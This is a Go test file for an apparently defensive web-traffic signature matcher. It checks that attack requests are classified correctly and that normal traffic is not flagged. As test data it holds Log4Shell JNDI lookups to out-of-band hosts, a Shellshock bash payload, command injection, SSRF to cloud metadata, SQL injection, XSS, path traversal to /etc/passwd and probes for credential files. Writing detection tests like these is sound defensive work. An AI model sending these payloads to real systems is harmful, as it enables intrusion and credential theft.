package sigs

import (
	"testing"

	"github.com/franciscogfsm/Veyl/engine/internal/sensor"
)

const chrome = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

func TestAttacks(t *testing.T) {
	for _, c := range []struct {
		path, ua string
		status   int
		family   string
	}{
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", chrome, 404, "cve_exploit"},
		{"/cgi-bin/.%2e/.%2e/.%2e/bin/sh", "", 400, "cve_exploit"},
		{"/_ignition/execute-solution", "Mozilla/5.0", 404, "cve_exploit"},
		{"/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array", "", 404, "cve_exploit"},
		{"/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession", "", 404, "cve_exploit"},
		{"/autodiscover/autodiscover.json?@zdi/Powershell", "", 404, "cve_exploit"},
		{"/mgmt/tm/util/bash", "", 404, "cve_exploit"},
		{"/@fs/etc/passwd?raw??", chrome, 404, "cve_exploit"},
		{"/wp-content/plugins/revslider/temp/update_extract/x.php", chrome, 404, "cve_exploit"},
		{"/c99.php", chrome, 404, "webshell"},
		{"/wp-content/uploads/alfa-rex.php", chrome, 404, "webshell"},
		{"/phpmyadmin/index.php", chrome, 404, "admin_probe"},
		{"/crx/packmgr/index.jsp", chrome, 404, "admin_probe"},
		{"/h2-console/", chrome, 404, "admin_probe"},
		{"/__nextjs_original-stack-frame?file=x", chrome, 404, "framework_probe"},
		{"/.next/server/pages-manifest.json", chrome, 404, "source_disclosure"},
		{"/.vercel/project.json", chrome, 404, "source_disclosure"},
		{"/.git-credentials", chrome, 404, "secrets"},
		{"/.kube/config", chrome, 404, "secrets"},
		{"/terraform.tfstate", chrome, 404, "secrets"},
		{"/db_backup.sql.gz", chrome, 404, "source_disclosure"},
		{"/wp-content/plugins/elementor/readme.txt", "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)", 404, "source_disclosure"},
		{"/.claude/settings.json", chrome, 404, "secrets"},
		{"/", "artex-pentest/1.0", 200, "attack_marker"},
		{"/", "Mozilla/5.0 (Compatible Exploit)", 200, "attack_marker"},
		{"/api/users", "PentAGI/1.2", 200, "attack_marker"},
		{"/zzz-nonexistent-xyz123", chrome, 404, "attack_marker"},
		{"/", "antifox-enrich/1.0", 200, "attack_marker"},
		{"/", "Mozilla/5.0 (compatible; ArtExVerify/1.0)", 200, "attack_marker"},
		{"/", "raptor/0.1 (+https://github.com/gadievron/raptor)", 200, "attack_marker"},
		{"/this-path-does-not-exist-raptor-probe", chrome, 404, "attack_marker"},
		{"/nrsplt_baseline_404_check_9x7", chrome, 404, "attack_marker"},
		{"/", "${jndi:ldap://x.oast.fun/a}", 200, "traversal_injection"},
		{"/", "() { :; }; /bin/bash -c 'id'", 200, "traversal_injection"},
		{"/api/oembed?url=http%3A%2F%2Fc3k2.oast.fun%2Fx", chrome, 400, "oob_callback"},
		{"/?x=%24%7Bjndi%3Aldap%3A%2F%2F1.2.3.4%2Fa%7D", chrome, 200, "traversal_injection"},
		{"/search?q=%7B%7B7*7%7D%7D", chrome, 200, "traversal_injection"},
		{"/api/items?sort[$ne]=1", chrome, 200, "traversal_injection"},
		{"/api/x?__proto__[isAdmin]=true", chrome, 200, "traversal_injection"},
		{"/?cmd=ls%3B%20id", chrome, 200, "traversal_injection"},
		{"/redirect?to=%0d%0aSet-Cookie:%20x=1", chrome, 200, "traversal_injection"},
		{"/_next/image?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F&w=640&q=75", chrome, 400, "traversal_injection"},
		{"/api/fetch?u=http%3A%2F%2F2130706433%2F", chrome, 200, "traversal_injection"},
		{"/products?cat=1%20AND%205823%3D5823", chrome, 200, "traversal_injection"},
		{"/products?cat=1%27%20OR%20%271%27%3D%271", chrome, 200, "exploit_payload"}, // any parameter, not only the common ones
		{"/products?ref=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", chrome, 200, "exploit_payload"},
		{"/graphql?operationName=x&variables=%7B%7D&query2=%7B__schema%7Btypes%7Bname%7D%7D%7D", chrome, 200, "recon_artifacts"},
		{"/", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000562)", 404, "scanner_tooling"},
		{"/", "Fuzz Faster U Fool v2.1.0-dev", 404, "scanner_tooling"},
		{"/", "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", 404, "scanner_tooling"},
	} {
		if h := Match(sensor.Request{RawPath: c.path, UserAgent: c.ua, Status: c.status}, ""); h.Family != c.family {
			t.Errorf("%s (%q, %d) = %q %q, want %q", c.path, c.ua, c.status, h.Family, h.Name, c.family)
		}
	}
}

// Normal traffic: real visitors, crawlers, apps and monitors. Nothing beyond a plain 404/401 or,
// for payload-looking searches, the lookalike family (which needs repetition to mean anything).
func TestNormalTrafficStaysQuiet(t *testing.T) {
	// admin_probe and recon_artifacts from the base sensors (no signature name) are generic families the
	// engine weighs as context: a real /wp-admin or a source map is fine. The library must add nothing.
	ok := map[string]bool{"": true, "not_found": true, "auth_failure": true}
	base := map[string]bool{"admin_probe": true, "recon_artifacts": true}
	for _, c := range []struct {
		path, ua string
		status   int
	}{
		{"/", chrome, 200}, {"/docs/install", chrome, 200}, {"/_next/static/chunks/main-app-3d9e0b.js", chrome, 200},
		{"/_next/image?url=%2Fhero.png&w=1080&q=75", chrome, 200}, {"/pricing?_rsc=1x9fz", chrome, 200},
		{"/?utm_source=newsletter&utm_medium=email&name=%7B%7Bfirst_name%7D%7D", chrome, 200}, // unrendered merge tag
		{"/browserconfig.xml", chrome, 404}, {"/apple-touch-icon-precomposed.png", chrome, 404}, {"/favicon.ico", chrome, 404},
		{"/.well-known/change-password", chrome, 404}, {"/.well-known/assetlinks.json", chrome, 404}, {"/ads.txt", chrome, 404},
		{"/.well-known/security.txt", chrome, 404}, {"/manifest.json", chrome, 404}, {"/sw.js", chrome, 404},
		{"/autodiscover/autodiscover.xml", "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.17928; Pro)", 404},
		{"/locales/en/translation.json", chrome, 404}, {"/users/new", chrome, 404}, {"/app/login", chrome, 404},
		{"/wp-content/uploads/2021/05/cover.jpg", "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)", 404},
		{"/wp-content/plugins/elementor/assets/js/frontend.min.js", chrome, 404}, {"/wp-content/plugins/elementor/readme.txt", chrome, 200},
		{"/feed/", chrome, 404}, {"/category/news/", chrome, 404}, {"/?p=123", chrome, 200}, {"/index.html", chrome, 404},
		{"/blog/how-sql-injection-union-select-works", chrome, 200}, {"/blog/what-is-etc-passwd", chrome, 200},
		{"/blog/old-post.html", chrome, 404}, {"/docs/config", chrome, 404}, {"/github", chrome, 404}, {"/.github", chrome, 404},
		{"/topics/sap/intro", chrome, 404}, {"/mlb", chrome, 404}, {"/admin", chrome, 307}, {"/wp-admin/", chrome, 200},
		{"/auth/callback?code=4%2F0AeaYSHB&state=af0ifjsldkj&redirect_uri=http%3A%2F%2Flocalhost%3A3000%2Fcallback", chrome, 200},
		{"/login?next=%2Fdashboard", chrome, 200}, {"/share?url=https%3A%2F%2Fexample.com%2Fpost%2F12", chrome, 200},
		{"/api/hook?target=https%3A%2F%2Fwebhook.site%2Fabc", chrome, 200}, {"/download?file=invoice-2024-03.pdf", chrome, 200},
		{"/search?q=C%2B%2B%3B+id+card", chrome, 200}, {"/search?q=rock+%27n%27+roll", chrome, 200}, {"/search?q=50%25+off", chrome, 200},
		{"/api/products?filter=%7B%22price%22%3A%7B%22min%22%3A10%7D%7D", chrome, 200}, {"/products?sort=price&filter=size%3AM", chrome, 200},
		{"/api/health", "UptimeRobot/2.0", 200}, {"/api/v1/me", "VeylApp/1.2 CFNetwork/1494 Darwin/23.4.0", 404},
		{"/", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", 200},
		{"/", "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; ClaudeBot/1.0; +claudebot@anthropic.com)", 200},
		{"/", "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; ChatGPT-User/1.0; +https://openai.com/bot", 200},
		{"/", "python-requests/2.31.0", 200}, {"/", "curl/8.5.0", 200}, {"/", "Go-http-client/2.0", 200}, {"/", "", 200},
		{"/", "Cartex/1.0", 200}, {"/", "smartex-agent/2.0", 200}, {"/", "Artex/1.0 (iPhone; iOS 18.1)", 200}, {"/", "Autoptimize/3.1", 200},
		{"/api/auth/session", chrome, 401}, {"/api/v1/config", chrome, 404}, {"/static/js/main.js.map", chrome, 200},
		{"/auth/magic?token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIn0.c2ln", chrome, 200}, {"/redirect?to=%2Fdocs%2Fapi", chrome, 200},
		{"/_next/image?url=https%3A%2F%2Fcdn.example.com%2Fa.png&w=64&q=75", chrome, 200}, {"/docs/prototype-boards", chrome, 200},
		{"/blog/var/task-runner", chrome, 200}, {"/login?next=https%3A%2F%2Fapp.example.com%2F", chrome, 200}, {"/search?q=docker-compose.yml", chrome, 200},
	} {
		h := Match(sensor.Request{RawPath: c.path, UserAgent: c.ua, Status: c.status}, "")
		if !ok[h.Family] && !(base[h.Family] && h.Name == "") {
			t.Errorf("normal %s (%q, %d) matched %q %q", c.path, c.ua, c.status, h.Family, h.Name)
		}
	}
}

func BenchmarkMatch(b *testing.B) {
	reqs := []sensor.Request{ // a typical mix: mostly served pages and assets, some misses
		{RawPath: "/docs/install", UserAgent: chrome, Status: 200},
		{RawPath: "/_next/static/chunks/main-app-3d9e0b.js", UserAgent: chrome, Status: 200},
		{RawPath: "/pricing?utm_source=x&_rsc=abc", UserAgent: chrome, Status: 200},
		{RawPath: "/blog/old-post", UserAgent: chrome, Status: 404},
		{RawPath: "/wp-login.php", UserAgent: chrome, Status: 404},
	}
	for i := 0; b.Loop(); i++ {
		Match(reqs[i%len(reqs)], "")
	}
}

// The elite-tier gaps found by an external red-team run: verbs, cache deception, null bytes,
// header-borne payloads that drains do carry (user agent, referer) and 200-answered CVE markers.
func TestEliteTier(t *testing.T) {
	for _, c := range []struct {
		r      sensor.Request
		family string
	}{
		{sensor.Request{RawPath: "/", Method: "PROPFIND", UserAgent: chrome, Status: 405}, "protocol_abuse"},
		{sensor.Request{RawPath: "/", Method: "TRACE", UserAgent: chrome, Status: 405}, "protocol_abuse"},
		{sensor.Request{RawPath: "/api/settings/profile.css", Method: "GET", UserAgent: chrome, Status: 200}, "protocol_abuse"},
		{sensor.Request{RawPath: "/account;x.css", UserAgent: chrome, Status: 200}, "protocol_abuse"},
		{sensor.Request{RawPath: "/account%23.js", UserAgent: chrome, Status: 200}, "protocol_abuse"},
		{sensor.Request{RawPath: "/admin%00.css", UserAgent: chrome, Status: 200}, "protocol_abuse"},
		{sensor.Request{RawPath: "/download?f=report.pdf%00.txt", UserAgent: chrome, Status: 200}, "protocol_abuse"},
		{sensor.Request{RawPath: "/api/users?$where=sleep(1000)", UserAgent: chrome, Status: 200}, "traversal_injection"},
		{sensor.Request{RawPath: "/", UserAgent: "Mozilla/5.0' OR 1=1-- ", Status: 200}, "traversal_injection"},
		{sensor.Request{RawPath: "/", UserAgent: "<script>alert(1)</script>", Status: 200}, "traversal_injection"},
		{sensor.Request{RawPath: "/", UserAgent: chrome, Referer: "https://x.com/?a=${jndi:ldap://e.oast.fun/a}", Status: 200}, "oob_callback"},
		{sensor.Request{RawPath: "/", UserAgent: chrome, Referer: "https://x.com/../../etc/passwd", Status: 200}, "traversal_injection"},
		{sensor.Request{RawPath: "/blog?__nextDataReq=1", UserAgent: chrome, Status: 200}, "cve_exploit"},
		{sensor.Request{RawPath: "/@fs/etc/passwd?import&raw??", UserAgent: chrome, Status: 200}, "cve_exploit"},
		{sensor.Request{RawPath: "/p/u/doAuthentication.do", UserAgent: chrome, Status: 404}, "cve_exploit"},
		{sensor.Request{RawPath: "/hax?jsp=/app/rest/users;.jsp", UserAgent: chrome, Status: 404}, "cve_exploit"},
	} {
		if h := Match(c.r, ""); h.Family != c.family {
			t.Errorf("%+v = %q %q, want %q", c.r, h.Family, h.Name, c.family)
		}
	}
	for _, r := range []sensor.Request{ // ordinary traffic the new checks must leave alone
		{RawPath: "/", Method: "GET", UserAgent: chrome, Status: 200},
		{RawPath: "/api/data", Method: "OPTIONS", UserAgent: chrome, Status: 204},
		{RawPath: "/api/og.png", UserAgent: chrome, Status: 200},
		{RawPath: "/api/script.js", UserAgent: chrome, Status: 200},
		{RawPath: "/styles/site.css", UserAgent: chrome, Status: 200},
		{RawPath: "/_next/static/css/app.css", UserAgent: chrome, Status: 200},
		{RawPath: "/", UserAgent: chrome, Referer: "https://www.google.com/search?q=union+select+%3Cscript%3E", Status: 200},
		{RawPath: "/", UserAgent: "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1", Status: 200},
		{RawPath: "/pricing?price=$10", UserAgent: chrome, Status: 200},
	} {
		if h := Match(r, ""); h.Family != "" {
			t.Errorf("normal %+v matched %q %q", r, h.Family, h.Name)
		}
	}
}
